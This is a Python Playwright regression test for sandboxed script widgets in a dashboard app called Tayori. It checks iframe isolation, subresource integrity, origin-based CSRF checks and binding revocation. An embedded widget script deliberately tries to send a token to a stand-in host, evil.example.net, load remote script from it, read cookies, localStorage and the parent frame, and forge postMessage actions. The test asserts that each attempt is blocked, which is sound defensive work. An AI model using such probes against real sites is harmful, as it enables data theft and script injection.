"""Real Chromium regression for generic registered script dashboards.

No application dependency on a recipe or chart package. The optional local
recipe fixture exercises a user-declared bundled third-party npm library.
"""
import base64
import hashlib
import json
import mimetypes
import os
from pathlib import Path
import socket
import tempfile
import threading
import time
import unittest
from urllib.parse import urlsplit
from unittest.mock import patch
from fastapi import FastAPI, HTTPException, Request
from tayori.auth.security import require_browser_origin
import uvicorn
from tayori.core.database import run
from tayori.core.identity import identity, workspace
from tayori.core.migrations import initialize_database
from tayori.resources import service as r
from tayori.artifacts import web, bindings, scripts, actions
from tayori.web.views import page

try:
    from playwright.sync_api import sync_playwright, expect
except ImportError:
    sync_playwright=None

PNG=base64.b64decode("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mP8/x8AAwMCAO+jf0sAAAAASUVORK5CYII=")
CHART_URL="https://cdn.example.com/chart-v1.js"
IMAGE_URL="https://assets.example.com/icon.png"
RECIPE_URL="https://cdn.jsdelivr.net/npm/@kumo-hq/recipe-visualizer@0.1.32/recipe-visualizer-element.js"
CHART_LIB=b"""window.ChartDemo={mount(root,value){const b=document.createElement('button');b.textContent='Chart: '+value;let n=value;b.onclick=()=>{b.textContent='Chart: '+(++n)};root.replaceChildren(b)}}"""
CHART_SCRIPT="""
const root=document.getElementById('app');
const meter=document.createElement('section');root.append(meter);
const image=document.createElement('img');image.src='https://assets.example.com/icon.png';image.alt='Public chart icon';root.append(image);
const security=document.createElement('p');security.id='security';root.append(security);
const checks=[];
for(const fn of [()=>top.document.body,()=>parent.document.body,()=>document.cookie,()=>localStorage.getItem('bridge_session')]){
 try { fn();checks.push('FAIL') } catch {checks.push('blocked')}
}
security.textContent=checks.join(',');
TayoriWidget.subscribe(data=>{
 if(data && data.selected!==null) ChartDemo.mount(meter,data.selected);
 else meter.textContent='Binding unavailable';
});
const bad=document.createElement('button');bad.textContent='Try unapproved requests';root.append(bad);
bad.onclick=()=>{
 fetch('https://evil.example.net/exfil?token=x').catch(()=>{});
 new Image().src='https://evil.example.net/image?token=x';
 const tag=document.createElement('script');tag.src='https://evil.example.net/code.js';document.body.append(tag);
 parent.postMessage({type:'tayori:artifact-action',alias:'poll',answer:'Yes'},'*');
 top.postMessage({type:'tayori:artifact-action',alias:'poll',answer:'Yes'},'*');
 try{top.location='https://evil.example.net/top'}catch{}
};
const nav=document.createElement('button');nav.textContent='Try self navigation';root.append(nav);
nav.onclick=()=>{location.href='https://evil.example.net/navigation?token=x'};
"""
RECIPE_SCRIPT="""
const root=document.getElementById('app');
const w=document.createElement('recipe-visualizer');root.append(w);
TayoriWidget.subscribe(data=>{if(data?.recipe)w.recipe=data.recipe;});
"""

def sri(raw):return "sha256-"+base64.b64encode(hashlib.sha256(raw).digest()).decode()


class BrowserOriginTests(unittest.TestCase):
    def request(self,origins):
        return Request({"type":"http","headers":[(b"origin",x.encode()) for x in origins]+[
            (b"host",b"foreign.example.test"),(b"x-forwarded-host",b"foreign.example.test"),
            (b"x-forwarded-proto",b"https")]})

    def test_only_configured_origin_with_browser_default_port(self):
        public="https://HOME-TAYORI.example.test:443/"
        require_browser_origin(self.request(["https://home-tayori.example.test"]),public)
        for origins in ([],["null"],["https://foreign.example.test"],["http://home-tayori.example.test"],
                        ["https://home-tayori.example.test:444"],["https://home-tayori.example.test/"],
                        ["https://home-tayori.example.test","https://home-tayori.example.test"],
                        ["https://home-tayori.example.test, https://foreign.example.test"]):
            with self.subTest(origins=origins),self.assertRaises(HTTPException) as raised:
                require_browser_origin(self.request(origins),public)
            self.assertEqual(raised.exception.status_code,403)


@unittest.skipUnless(sync_playwright and os.path.isfile(os.getenv("CHROMIUM_EXECUTABLE","/usr/bin/chromium")),"Playwright/Chromium unavailable")
class ScriptWidgetsBrowser(unittest.TestCase):
    def test_widgets_and_isolation(self):
        recipe_file=os.getenv("TAYORI_SCRIPT_RECIPE_FIXTURE")
        recipe_pkg=os.getenv("TAYORI_SCRIPT_RECIPE_LIBRARY")
        catalog=Path(os.environ["TAYORI_SCRIPT_CATALOG_DIR"]) if os.getenv("TAYORI_SCRIPT_CATALOG_DIR") else None
        recipe=json.loads(Path(recipe_file).read_text()) if recipe_file and recipe_pkg else None
        recipe_js=Path(recipe_pkg).read_bytes() if recipe else None
        with tempfile.TemporaryDirectory() as temp,patch.dict(os.environ,{"DATABASE_PATH":os.path.join(temp,"script.db")}):
            initialize_database(lambda c:None)
            run("INSERT INTO participants(owner,name) VALUES (?,?)",("test","owner"))
            run("INSERT INTO participants(owner,name) VALUES (?,?)",("test","editor"))
            ws=workspace.set("test");who=identity.set("owner")
            sock=socket.socket();sock.bind(("127.0.0.1",0));port=sock.getsockname()[1]
            a=r.create_artifact("Script widgets")["id"]
            ch=r.create_channel("Chart data",schema={"type":"object","properties":{"cpu":{"type":"number"},"private":{"type":"string"}}})["id"]
            r.publish_channel(ch,{"cpu":23,"private":"not selected"},0)
            bindings.bind_artifact_channel(a,"metrics",ch,{"cpu":"cpu","private":"private"})
            r.grant_access(a,"editor","editor")
            token=identity.set("editor")
            proposal=scripts.propose_artifact_script(a,"chart",[{"url":CHART_URL,"integrity":sri(CHART_LIB),"type":"classic"}],CHART_SCRIPT,{"selected":"metrics.cpu"},["https://assets.example.com"])
            direct=scripts.set_artifact_script(a,"editor-widget",[],"document.getElementById('app').textContent='Editor direct widget';",{},[])
            self.assertEqual(direct["status"],"active")
            identity.reset(token)
            self.assertEqual(proposal["status"],"pending")
            self.assertFalse(any(item["alias"]=="chart" for item in scripts.list_artifact_scripts(a)["scripts"]))
            # Deliberately incorrect integrity must not execute that library.
            scripts.set_artifact_script(a,"tampered",[{"url":CHART_URL,"integrity":sri(b"tampered"),"type":"classic"}],"document.getElementById('app').textContent=typeof ChartDemo;",{},[])
            question=r.create_channel("Question")["id"]
            r.publish_channel(question,{"question_id":"test","question":"Proceed?","options":["Yes","No"]},0)
            action=actions.bind_artifact_action(a,"poll",question)
            source='<div id="editor-widget" data-tayori-script-widget="editor-widget"></div><div id="chart" data-tayori-script-widget="chart"></div><div id="tampered" data-tayori-script-widget="tampered"></div><div data-tayori-action="poll"></div><script>parent.__unsafe=true</script>'
            if recipe:
                recipes=r.create_channel("Generic structured data",schema={"type":"object","properties":{"document":{"type":"object","x-tayori-bind":"json"}}})["id"]
                r.publish_channel(recipes,{"document":recipe},0);bindings.bind_artifact_channel(a,"details",recipes,{"document":"document"})
                scripts.set_artifact_script(a,"visualizer",[{"url":RECIPE_URL,"integrity":sri(recipe_js),"type":"module"}],RECIPE_SCRIPT,{"recipe":"details.document"},["https://cdn.jsdelivr.net","https://raw.githubusercontent.com"])
                source+='<div id="recipe" data-tayori-script-widget="visualizer"></div>'
            r.update_artifact(a,source,0)
            public=f"http://127.0.0.1:{port}"
            app=FastAPI();web.install(app,lambda request:{"id":"test"},lambda request:require_browser_origin(request,public),page)
            server=uvicorn.Server(uvicorn.Config(app,log_level="critical",lifespan="off"))
            thread=threading.Thread(target=server.run,kwargs={"sockets":[sock]},daemon=True);thread.start()
            try:
                for _ in range(100):
                    if server.started:break
                    time.sleep(.05)
                self.assertTrue(server.started)
                with sync_playwright() as p:
                    browser=p.chromium.launch(executable_path=os.getenv("CHROMIUM_EXECUTABLE","/usr/bin/chromium"),args=["--no-sandbox","--disable-dev-shm-usage"])
                    try:
                        screen=browser.new_page(viewport={"width":1400,"height":900})
                        bad_requests=[];dialogs=[]
                        screen.route("https://evil.example.net/**",lambda route:(bad_requests.append(route.request.url),route.abort()))
                        if os.getenv("TAYORI_SCRIPT_DEBUG"):
                            screen.on("console",lambda m:print("CONSOLE",m.type,m.text[:500],flush=True))
                            screen.on("pageerror",lambda e:print("ERROR",str(e),flush=True))
                            screen.on("request",lambda q:print("REQUEST",q.url[:160],flush=True))
                            screen.on("response",lambda q:print("RESPONSE",q.status,q.url[:160],flush=True))
                        screen.on("dialog",lambda d:(dialogs.append(d.message),d.dismiss()))
                        screen.route(CHART_URL,lambda route:route.fulfill(body=CHART_LIB,content_type="application/javascript",headers={"Access-Control-Allow-Origin":"*"}))
                        screen.route(IMAGE_URL,lambda route:route.fulfill(body=PNG,content_type="image/png",headers={"Access-Control-Allow-Origin":"*"}))
                        if recipe:
                            screen.route(RECIPE_URL,lambda route:route.fulfill(body=recipe_js,content_type="application/javascript",headers={"Access-Control-Allow-Origin":"*"}))
                            def route_catalog(route):
                                path=urlsplit(route.request.url).path
                                marker="cooking-catalog@main/" if "cdn.jsdelivr.net/" in route.request.url else "cooking-catalog/main/"
                                relative=path.split(marker,1)[-1]
                                path=catalog/relative
                                if path.is_file():route.fulfill(path=str(path),content_type=mimetypes.guess_type(str(path))[0] or "application/octet-stream",headers={"Access-Control-Allow-Origin":"*"})
                                else:route.fulfill(status=404)
                            screen.route("https://cdn.jsdelivr.net/gh/Kumo-HQ/cooking-catalog@main/**",route_catalog)
                            screen.route("https://raw.githubusercontent.com/Kumo-HQ/cooking-catalog/main/**",route_catalog)
                        screen.goto(f"http://127.0.0.1:{port}/dashboard/artifact/{a}",wait_until="domcontentloaded")
                        outer=screen.frame_locator("#artifact-frame")
                        expect(outer.frame_locator("#editor-widget iframe").locator("#app")).to_have_text("Editor direct widget",timeout=15000)
                        expect(outer.locator("#chart")).to_contain_text("awaiting script registration")
                        screen.locator("summary").filter(has_text="Script widgets (").click()
                        screen.locator("summary").filter(has_text="Pending: chart").click()
                        # The real CSRF gate rejects opaque or foreign origins without
                        # changing the proposal, even when Host or proxy headers are spoofed.
                        endpoint=public+"/dashboard/artifact-script"
                        form={"artifact_id":a,"proposal_id":proposal["proposal_id"],"operation":"approve_proposal"}
                        for origin in ("null","https://foreign.example.test"):
                            failed=screen.request.post(endpoint,form=form,headers={"Origin":origin,"X-Forwarded-Host":"foreign.example.test","X-Forwarded-Proto":"https"})
                            self.assertEqual(failed.status,403)
                            self.assertFalse(scripts.list_artifact_scripts(a)["scripts"] and any(x["alias"]=="chart" for x in scripts.list_artifact_scripts(a)["scripts"]))
                        # Native browser form navigation must actually send the
                        # configured origin. No stubbed origin checker.
                        with screen.expect_response(lambda res:res.url==endpoint and res.request.method=="POST") as posted:
                            screen.get_by_role("button",name="Approve exact proposal").click()
                        self.assertEqual(posted.value.status,303)
                        self.assertEqual(posted.value.request.header_value("origin"),public)
                        chart=outer.frame_locator("#chart iframe")
                        expect(chart.get_by_role("button",name="Chart: 23")).to_be_visible(timeout=15000)
                        expect(chart.locator("#security")).to_have_text("blocked,blocked,blocked,blocked")
                        expect(chart.get_by_alt_text("Public chart icon")).to_have_js_property("naturalWidth",1,timeout=5000)
                        expect(chart.locator("body")).to_contain_text("Chart: 23")
                        self.assertEqual(chart.locator("body").evaluate("el=>TayoriWidget.data"),{"selected":23})
                        self.assertEqual(chart.locator("body").evaluate("el=>window.origin"),"null")
                        chart.get_by_role("button",name="Chart: 23").click();expect(chart.get_by_role("button",name="Chart: 24")).to_be_visible()
                        expect(outer.frame_locator("#tampered iframe").locator("#app")).to_have_text("undefined")
                        chart.get_by_role("button",name="Try unapproved requests").click();screen.wait_for_timeout(700)
                        self.assertEqual(bad_requests,[]);self.assertEqual(dialogs,[])
                        self.assertEqual(r.list_channel_records(action["output_channel_id"])["records"],[])
                        expect(outer.get_by_role("button",name="Yes")).to_be_enabled()
                        # Existing action works only in trusted declarative outer frame.
                        r.publish_channel(ch,{"cpu":41,"private":"not selected"},1)
                        expect(chart.get_by_role("button",name="Chart: 41")).to_be_visible(timeout=10000)
                        if recipe:
                            visual=outer.frame_locator("#recipe iframe").locator("recipe-visualizer")
                            expect(visual.get_by_role("button",name="Table",exact=True)).to_be_visible(timeout=20000)
                            visual.get_by_role("button",name="Table",exact=True).click()
                            ingredient=visual.locator('[data-recipe-kind="ingredient"]').first
                            expect(ingredient).to_be_visible()
                            expect(ingredient.locator("img")).to_be_visible(timeout=10000)
                            self.assertTrue(ingredient.locator("img").evaluate("i=>i.complete&&i.naturalWidth>0"))
                            self.assertEqual(visual.locator('[data-recipe-kind="ingredient"]').count(),len(recipe["ingredients"]))
                            expect(visual.locator('[data-recipe-kind="ingredient"] img')).to_have_count(len(recipe["ingredients"]),timeout=10000)
                            self.assertTrue(visual.locator('[data-recipe-kind="ingredient"] img').evaluate_all("imgs=>imgs.every(i=>i.complete&&i.naturalWidth>0)"))
                            art=visual.locator('[data-recipe-kind="action"] img')
                            self.assertGreaterEqual(art.count(),len(recipe["actions"]))
                            self.assertTrue(art.evaluate_all("imgs=>imgs.every(i=>i.complete&&i.naturalWidth>0)"))
                            ingredient.hover();self.assertTrue(ingredient.evaluate("el=>el.style.boxShadow.length>0"))
                            ingredient.click();expect(visual.get_by_role("region",name="Recipe details")).to_be_visible()
                            visual.get_by_role("button",name="Close",exact=True).click()
                            for mode in ("Graph","Gantt","Table"):
                                visual.get_by_role("button",name=mode,exact=True).click()
                                node=visual.locator('[data-recipe-kind="action"]').first
                                expect(node).to_be_visible()
                                node.click();expect(visual.get_by_role("region",name="Recipe details")).to_be_visible()
                                visual.get_by_role("button",name="Close",exact=True).click()
                            if os.getenv("TAYORI_SCRIPT_RECIPE_SCREENSHOT"):
                                screen.locator("#artifact-frame").screenshot(path=os.environ["TAYORI_SCRIPT_RECIPE_SCREENSHOT"])
                        # Revocation recreates the child and never delivers old selected data.
                        bindings.revoke_artifact_binding(a,"metrics",1)
                        expect(chart.locator("body")).to_contain_text("Binding unavailable",timeout=12000)
                        self.assertEqual(chart.locator("body").evaluate("el=>TayoriWidget.data"),{"selected":None})
                        chart.get_by_role("button",name="Try self navigation").click()
                        screen.wait_for_timeout(600);self.assertEqual(bad_requests,[])
                        scripts.admin_revoke("test",a,"chart",1)
                        expect(outer.locator("#chart")).to_contain_text("awaiting script registration",timeout=12000)
                        r.revoke_access(a,"editor")
                        expect(outer.locator("#editor-widget")).to_contain_text("awaiting script registration",timeout=12000)
                        self.assertIsNone(screen.evaluate("window.__unsafe"))
                    finally:browser.close()
            finally:
                server.should_exit=True;thread.join(timeout=5);sock.close();identity.reset(who);workspace.reset(ws)


if __name__=="__main__":unittest.main()
